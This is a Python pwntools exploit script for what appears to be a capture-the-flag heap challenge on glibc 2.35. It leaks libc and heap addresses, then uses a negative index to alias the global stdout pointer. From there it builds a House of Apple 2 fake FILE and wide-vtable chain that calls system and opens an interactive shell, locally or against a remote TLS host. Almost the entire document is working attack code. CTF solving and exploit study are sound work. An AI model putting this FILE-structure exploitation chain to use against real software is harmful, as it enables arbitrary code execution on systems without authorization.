#!/usr/bin/env python3
"""Exploit for chal/challenge.

Usage:
    python3 solve.py                         # local, using Ubuntu 22.04 libc
    python3 solve.py HOST PORT               # remote service
    python3 solve.py --libc /path/to/libc.so.6 HOST PORT

The challenge reads every menu number with read(..., 4), so numbers are sent
as exactly four bytes.  Do not change the helpers to send newline-terminated
strings.
"""

from __future__ import annotations

import argparse
import os
from pathlib import Path

from pwn import ELF, context, gdb, log, p64, process, remote, u64


BIN = Path(__file__).resolve().parent / "chal" / "challenge"
DEFAULT_LIBC = Path("/tmp/libc235/lib/x86_64-linux-gnu/libc.so.6")
DEFAULT_LOADER = Path("/tmp/libc235/lib/x86_64-linux-gnu/ld-linux-x86-64.so.2")

# Ubuntu 22.04 / glibc 2.35.  Override this if the remote gives another libc.
DEFAULT_UNSORTED_DELTA = 0x21ACE0

# This is the user-data offset of note 4 after the leak/setup allocations.
# It is stable for the supplied Ubuntu 22.04 allocator and can be overridden
# for a different malloc build.
DEFAULT_FAKE_STDOUT_LOW12 = 0x8B0

context.arch = "amd64"
context.log_level = "info"


def parse_int(value: str) -> int:
    return int(value, 0)


parser = argparse.ArgumentParser(description="doyounow pwntools exploit")
parser.add_argument("host", nargs="?", help="remote host")
parser.add_argument("port", nargs="?", type=int, help="remote port")
parser.add_argument("--libc", help="matching libc.so.6 for symbol offsets")
parser.add_argument("--loader", help="matching ld-linux-x86-64.so.2 for local runs")
parser.add_argument(
    "--plain",
    action="store_true",
    help="disable TLS for remote mode (TLS is enabled by default)",
)
parser.add_argument(
    "--libc-leak-offset",
    type=parse_int,
    default=DEFAULT_UNSORTED_DELTA,
    help="unsorted-bin leak minus libc base (default: 0x21ace0)",
)
parser.add_argument(
    "--fake-stdout-low12",
    type=parse_int,
    default=DEFAULT_FAKE_STDOUT_LOW12,
    help="low 12 bits of the prepared fake stdout chunk (default: 0x8b0)",
)
parser.add_argument("--gdb", action="store_true", help="run the local process under gdb")
cli = parser.parse_args()

if (cli.host is None) != (cli.port is None):
    parser.error("give both HOST and PORT for remote mode")
if cli.gdb and cli.host is not None:
    parser.error("--gdb is only for local mode")


def find_libc() -> Path:
    candidate = cli.libc or os.environ.get("LIBC")
    if candidate:
        path = Path(candidate).expanduser().resolve()
    elif DEFAULT_LIBC.exists():
        path = DEFAULT_LIBC
    else:
        path = Path("/lib/x86_64-linux-gnu/libc.so.6")

    if not path.exists():
        raise SystemExit(f"libc not found: {path}; pass --libc /path/to/libc.so.6")
    return path


libc_path = find_libc()
libc = ELF(str(libc_path), checksec=False)
elf = ELF(str(BIN), checksec=False)


def local_argv() -> list[str]:
    loader = Path(cli.loader).expanduser() if cli.loader else None
    if loader is None and DEFAULT_LOADER.exists() and libc_path == DEFAULT_LIBC:
        loader = DEFAULT_LOADER
    if loader is None:
        sibling = libc_path.parent / "ld-linux-x86-64.so.2"
        if sibling.exists():
            loader = sibling

    if loader is None:
        log.warning("no matching loader selected; using the host loader")
        return [str(BIN)]

    return [str(loader), "--library-path", str(libc_path.parent), str(BIN)]


def start():
    if cli.host is not None:
        # The challenge endpoint uses TLS/SNI rather than plain TCP.
        return remote(cli.host, cli.port, ssl=not cli.plain, sni=cli.host)

    argv = local_argv()
    if cli.gdb:
        return gdb.debug(argv, gdbscript="set pagination off\ncontinue")
    return process(argv)


io = start()


def num4(value: int) -> bytes:
    """Encode a number exactly as the vulnerable read_num() expects."""

    if value < 0:
        encoded = f"-{abs(value):03d}".encode()
    else:
        encoded = f"{value:04d}".encode()
    if len(encoded) != 4:
        raise ValueError(f"number does not fit read_num's four-byte read: {value}")
    return encoded


def read_num(value: int) -> None:
    io.sendafter(b">>\n", num4(value))


def add_note(index: int, size: int) -> None:
    read_num(1)
    read_num(index)
    read_num(size)


def delete_note(index: int) -> None:
    read_num(2)
    read_num(index)


def edit_note(index: int, data: bytes) -> None:
    read_num(3)
    read_num(index)
    io.send(data)


def show_note(index: int) -> bytes:
    read_num(4)
    read_num(index)
    io.recvuntil(b"Nanja koriya!!!\n")
    return io.recvuntil(b"\n", drop=True)


def put_qword(blob: bytearray, offset: int, value: int) -> None:
    blob[offset : offset + 8] = p64(value)


def seed_stdout_payload(fake_stdout: int, libc_base: int) -> bytes:
    """A valid ordinary FILE, used while malloc recycles the tcache chunk."""

    size = 0x300
    payload = bytearray(size)
    put_qword(payload, 0x20, fake_stdout + 0x280)  # write_base
    put_qword(payload, 0x28, fake_stdout + 0x280)  # write_ptr
    put_qword(payload, 0x30, fake_stdout + 0x300)  # write_end
    put_qword(payload, 0x38, fake_stdout + 0x280)  # buf_base
    put_qword(payload, 0x40, fake_stdout + 0x300)  # buf_end
    put_qword(payload, 0x48, 1)  # fileno
    put_qword(payload, 0x70, 1)
    put_qword(payload, 0x88, fake_stdout + 0x2F0)  # unlocked fake lock
    put_qword(payload, 0xD8, libc_base + libc.symbols["_IO_file_jumps"])
    return bytes(payload)


def house_of_apple_payload(fake_stdout: int, libc_base: int) -> bytes:
    """Build the second-stage FILE/wide-data/vtable chain."""

    size = 0x300
    payload = bytearray(size)
    wide_data = fake_stdout + 0x100
    wide_vtable = fake_stdout + 0x200

    # FILE.  The first bytes are both _flags and the command passed to system.
    payload[0:4] = b" sh\x00"
    put_qword(payload, 0x20, 0)  # _IO_write_base
    put_qword(payload, 0x28, 1)  # _IO_write_ptr, forces the write path
    put_qword(payload, 0x70, 1)  # fileno
    put_qword(payload, 0x88, fake_stdout + 0x2F0)  # writable unlocked lock
    put_qword(payload, 0xA0, wide_data)  # _wide_data
    put_qword(payload, 0xC0, 0xFFFFFFFFFFFFFFFF)  # _mode = -1
    put_qword(payload, 0xD8, libc_base + libc.symbols["_IO_wfile_jumps"])

    # _IO_wide_data.  Keep it away from the FILE fields: +0x20/+0x28 are
    # the wide write pointers and +0x30 is the wide buffer base.
    wide_offset = wide_data - fake_stdout
    put_qword(payload, wide_offset + 0x18, 0)
    put_qword(payload, wide_offset + 0x20, 0)
    put_qword(payload, wide_offset + 0x28, 0)
    put_qword(payload, wide_offset + 0x30, 0)
    put_qword(payload, wide_offset + 0x40, 0)
    put_qword(payload, wide_offset + 0x48, 0)
    put_qword(payload, wide_offset + 0x50, 0)
    put_qword(payload, wide_offset + 0xE0, wide_vtable)

    # _IO_wdoallocbuf calls [wide_vtable + 0x68].
    put_qword(
        payload,
        wide_vtable - fake_stdout + 0x68,
        libc_base + libc.symbols["system"],
    )
    return bytes(payload)


log.info(f"binary: {BIN}")
log.info(f"libc:   {libc_path}")

# 1. Unsorted-bin reuse leaks a libc pointer from note 0.
add_note(0, 1200)
add_note(1, 16)  # prevent top-chunk consolidation
delete_note(0)
add_note(0, 1200)
libc_leak = u64(show_note(0).ljust(8, b"\x00"))
libc_base = libc_leak - cli.libc_leak_offset
log.success(f"libc leak: {libc_leak:#x}")
log.success(f"libc base: {libc_base:#x}")

# 2. Tcache safe-linking leaks a heap page from note 2.
add_note(2, 256)
add_note(3, 16)
delete_note(2)
add_note(2, 256)
heap_page = u64(show_note(2).ljust(8, b"\x00"))
fake_stdout = (heap_page << 12) | cli.fake_stdout_low12
log.success(f"heap page leak: {heap_page:#x}")
log.success(f"fake stdout:   {fake_stdout:#x}")

# 3. Prepare the exact chunk that will later become stdout.  It is freed to
# tcache only after its ordinary FILE contents are in place; add(-6, ...) then
# points the global stdout at this recycled chunk and its final puts() remains
# harmless.
add_note(4, 768)
add_note(5, 16)
edit_note(4, seed_stdout_payload(fake_stdout, libc_base))
delete_note(4)
add_note(-6, 768)  # Notes[-6].chunk aliases the global stdout pointer

# 4. Output is now buffered by the seed FILE, so prompts are intentionally
# not awaited.  Feed menu=3, index=-6, then arm House of Apple 2.
io.send(num4(3) + num4(-6))
io.send(house_of_apple_payload(fake_stdout, libc_base))

log.success("House of Apple 2 armed; interactive shell follows")
io.interactive()
